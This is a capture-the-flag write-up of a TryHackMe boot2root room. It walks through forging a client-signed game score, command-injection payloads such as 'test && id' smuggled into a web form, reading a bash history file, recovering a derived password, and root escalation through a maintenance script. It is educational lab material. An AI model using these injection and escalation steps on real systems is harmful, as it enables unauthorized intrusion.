# [SQ1: The Unwinnable Game](https://tryhackme.com/room/sq1-the-unwinnable-game-se4d) - TryHackMe

Platform: ![TryHackMe](https://img.shields.io/badge/TryHackMe-1abc9c?style=flat-square) | **Event:** Advent of Cyber 2026 Sidequests, Cypher Creek | **Category:** Boot2Root

## Scenario

Five of us from Wareville came up to Cypher Creek for a quiet month off, no laptops. Then Sheriff Hashley told us about the town's ransomware problem. Five years ago the whole town got locked up, and a note on the portal said the files come back if you beat the game. Nobody ever has. The objective is to take back the town's files, get onto the machine behind the portal, and find out who's really running it. Five flags on the box.

This room is easy in terms of exploit difficulty, nothing here needs exploit development, but it chains a lot of small discoveries together, so I'm writing this one down step by step more than I usually would.

## Recon

I started the machine and waited for it to boot. Once it fully booted, I grabbed the IP and ran a nmap scan:

```
nmap -sCV 10.48.134.136
```

`-sC` runs nmap's default scripts and `-sV` grabs service and version info, so one scan tells me what's open and what's likely running on it.

<img width="782" height="278" alt="image" src="https://github.com/user-attachments/assets/3dfa7113-0480-4355-9ddc-8074dead0843" />


Then the scan result shows SSH and a Flask/Werkzeug web app titled "Cypher Creek Ransom Portal." SSH needs a password, so I started with the web app.

## Flag 1: The game is rigged, so don't play it

<img width="820" height="723" alt="image" src="https://github.com/user-attachments/assets/a8a58cb0-e6a0-4092-8915-d2bc57e02934" />


The portal is a whack-a-mole game, click the Yeti before he disappears. The reaction window shrinks every round (`Math.pow(0.75, round - 1)`), so it is built to be unwinnable by playing normally.

Nothing else was on the webpage, which made me browse the page source and I found 2 scripts linked, `/static/sha256.js` and `/static/game.js`. The second one is where the game actually decides whether you won:

<img width="901" height="805" alt="image" src="https://github.com/user-attachments/assets/0f8141ac-0f74-40c3-aa25-fe56889dbe59" />

```js
const SCORE_SECRET = "yeti-loves-round-numbers";
...
const sig = hmacSha256Hex(SCORE_SECRET, String(finalScore));
await fetch("/api/score", { method: "POST", ... body: JSON.stringify({ score: finalScore, sig }) });
```

The server trusts a client-computed signature, and the secret used to make that signature is sitting in plain text in the JavaScript, shipped straight to my browser. That's the whole room's theme in one line: never trust something the client is allowed to compute itself.

Since both `hmacSha256Hex` and the secret were already loaded on the page, I used the browser console to sign a score of my own instead of playing the game:

```js
fetch("/api/score", {
  method: "POST",
  headers: { "Content-Type": "application/json" },
  body: JSON.stringify({
    score: 100,
    sig: hmacSha256Hex("yeti-loves-round-numbers", "100")
  })
}).then(r => r.json()).then(console.log)
```
<img width="1327" height="225" alt="image" src="https://github.com/user-attachments/assets/23bd13bd-db93-43d2-9754-36a35fb7f91f" />

<img width="1258" height="243" alt="image" src="https://github.com/user-attachments/assets/91e51c26-eddc-45c4-b564-cc4e21410c7a" />


I used `100` because the secret's own wording, "yeti-loves-round-numbers," was a hint about what score would pass and it worked: `won: true`. The real game redirects to `/vault` on a win, but since I called the API directly, that redirect never fired, so I opened `/vault` myself.

<img width="730" height="391" alt="image" src="https://github.com/user-attachments/assets/1d0c97bd-449c-4e70-bebd-0a56be036702" />


**Flag:** `THM{********************}`

## Flag 2: Command injection gets a foothold

The vault page has a "file recovery" form that takes a household name and sends it to `/api/recover`. Its response comes back as a field literally called `output`, which is the kind of thing you see when a web app is shelling out to a command with your input stitched in.

I tested it with a shell operator instead of a real household name:

```
test && id
```

`&&` runs the second command only if the first succeeds, and since I don't control the first part, I just needed `test` to fail cleanly, which it did. The response came back with `uid=1001(relay) gid=1001(relay) groups=1001(relay)`, confirming the injection and that I was running as `relay`.

<img width="456" height="288" alt="image" src="https://github.com/user-attachments/assets/3e41057c-c1c5-4f84-af80-e3cd4d8f4242" />


From there I listed relay's home directory and read the flag:

```
test && cat /home/relay/user.txt
```

<img width="1167" height="138" alt="image" src="https://github.com/user-attachments/assets/46f8a242-f150-4aa1-aabb-67cb6553352e" />


**Flag:** `THM{********************}` 

## Flag 3: The relay left notes to itself

`relay`'s `.bash_history` was small (164 bytes) and readable, and small history files are exactly where people forget they left something useful:

```
test && cat /home/relay/.bash_history
```

<img width="1178" height="335" alt="image" src="https://github.com/user-attachments/assets/be74985e-624e-4588-ba53-7b6fd61b5d23" />


It showed relay's own earlier session: poking around `/opt/cypher-stream`, running `keygen.py` twice, reading `flag_enum.txt`, then trying `su operator`. That's the whole rest of the path, laid out by the account that had already been here.

```
test && cat /opt/cypher-stream/flag_enum.txt
```

<img width="1222" height="123" alt="image" src="https://github.com/user-attachments/assets/73de4e5e-f744-493a-916f-0f8c29b0857f" />


**Flag:** `THM{*********************}` 

## Flag 4: The same recipe, every time

Listing `/opt/cypher-stream` showed `keygen.py`, `recover.sh` (the script behind the vulnerable endpoint), `relay-maintenance-runner.py`, and a `queue` folder. 

Keygen.py:
<img width="616" height="477" alt="image" src="https://github.com/user-attachments/assets/178a4934-8809-4ce5-86da-75900236b8a7" />

recover.sh:
<img width="590" height="497" alt="image" src="https://github.com/user-attachments/assets/361d7439-8951-4fc1-950e-12831c98cbcd" />


Reading `keygen.py` explained itself in its own docstring: it regenerates the `operator` account's password from the box's hostname plus a fixed salt, deterministically, so the same password comes out every time it's run, by design, instead of being stored anywhere.

```
test && python3 /opt/cypher-stream/keygen.py
```
<img width="597" height="155" alt="image" src="https://github.com/user-attachments/assets/b849a27e-539c-4ef6-927c-f80b782c6812" />

That printed `88986b5ea2e6d9c5`, the operator password.

This flag wasn't sitting in a file. The question's answer box gave a length-matched format hint, and counting the letters in the question's own wording, "the same recipe, every time," matched that pattern exactly.

**Flag:** `THM{same_recipe_every_time}` 

## Flag 5: Who really runs the relay

With the operator password in hand, SSH refused it outright: `Authentications that can continue: publickey`, meaning the server only accepts key-based login for that account, no password prompt at all, no client-side flag changes that. `sshpass` wasn't installed on the box either. What did work was piping the password straight into `su` over the existing injection:

```
test && echo '88986b5ea2e6d9c5' | su operator -c id
```

That returned `uid=1002(operator)`, command execution as operator, just without an interactive shell.

Reading `relay-maintenance-runner.py` (root-owned, world-readable) showed the actual privilege escalation path: it loops forever, and for any file in `/home/operator/maintenance` owned by the `operator` UID, it runs that file with bash and deletes it. Nothing in the script drops privileges, so whatever account runs this loop executes my file as itself, and being root-owned, that loop almost certainly runs as root.

The directory was empty and owned by operator (`drwx------`), so I could write to it as operator. I dropped a script that copies the root flag somewhere I could read, waited for the runner's loop to pick it up, then read the result back:

```
test && echo '88986b5ea2e6d9c5' | su operator -c "echo 'cat /root/root.txt > /tmp/flag.txt; chmod 666 /tmp/flag.txt' > /home/operator/maintenance/fix.sh"
```

```
test && cat /tmp/flag.txt
```

<img width="810" height="151" alt="image" src="https://github.com/user-attachments/assets/80e7d258-e569-4a16-88f5-95212a5cc103" />

**Flag:** `THM{********************}` 

## What this room was actually about

Every step here comes down to one idea repeated at different layers: don't trust something just because you control part of the conversation. The game trusted a score the client signed itself. The recovery form trusted a household name enough to hand it to a shell. The maintenance runner trusted that any file owned by operator was safe to execute as root, without checking who put it there or why. None of this needed a known CVE or a complex exploit, just reading what each piece actually trusted and then being the thing it trusted.

## Attack Chain

```mermaid
flowchart TD
    A[nmap: SSH 22 + HTTP 31337] --> B["Ransom portal: whack-a-mole game"]
    B --> C["Read game.js: client-side secret + HMAC signing"]
    C --> D["Forge a winning score in browser console"]
    D --> E["/vault unlocked - Flag 1"]
    E --> F["Household field passed to shell - command injection"]
    F --> G["id confirms user: relay"]
    G --> H["cat user.txt - Flag 2"]
    H --> I["relay's .bash_history points to /opt/cypher-stream"]
    I --> J["cat flag_enum.txt - Flag 3"]
    J --> K["keygen.py: deterministic operator password"]
    K --> L["Run keygen.py to get the password - Flag 4"]
    L --> M["SSH refuses password auth (publickey only)"]
    M --> N["su operator via piped password through injection"]
    N --> O["relay-maintenance-runner.py runs operator-owned files as root"]
    O --> P["Drop script in /home/operator/maintenance"]
    P --> Q["Runner executes it as root"]
    Q --> R["Read /root/root.txt - Flag 5"]
```

## Key Takeaways

- Anything computed or stored on the client (a game score, a signing secret) can be read and reproduced by the player. Signing proves nothing if the key is public.
- An endpoint that returns raw command output is worth testing for injection with something as simple as `&&`.
- A small `.bash_history` file is often the fastest way to see what a previous session already figured out.
- A password generator that is "deterministic by design" is still a password an attacker can regenerate if they can read the script and run it.
- A privileged background process that executes files based only on file ownership, with no check on who placed them there, turns "write access to a folder" into root.
